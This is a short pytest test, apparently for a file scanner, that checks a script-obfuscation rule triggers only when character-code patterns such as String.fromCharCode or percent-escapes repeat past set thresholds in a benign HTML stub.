@pytest.mark.parametrize(
    "piece, enough", [("CHR (65)&", 12), ("String.fromCharCode(1)+", 12), ("%41", 80), ("\\u0041", 80)],
)
def test_the_codes_of_characters_are_counted_as_before(piece: str, enough: int) -> None:
    for number, expected in ((enough, True), (enough - 1, False)):
        code = "<script> function x() {} var s = 1;\n" + (piece + "\n") * number
        assert ("script_obfuscation" in rules_of(H.analyze("/t/a.html", code.encode()))) is expected
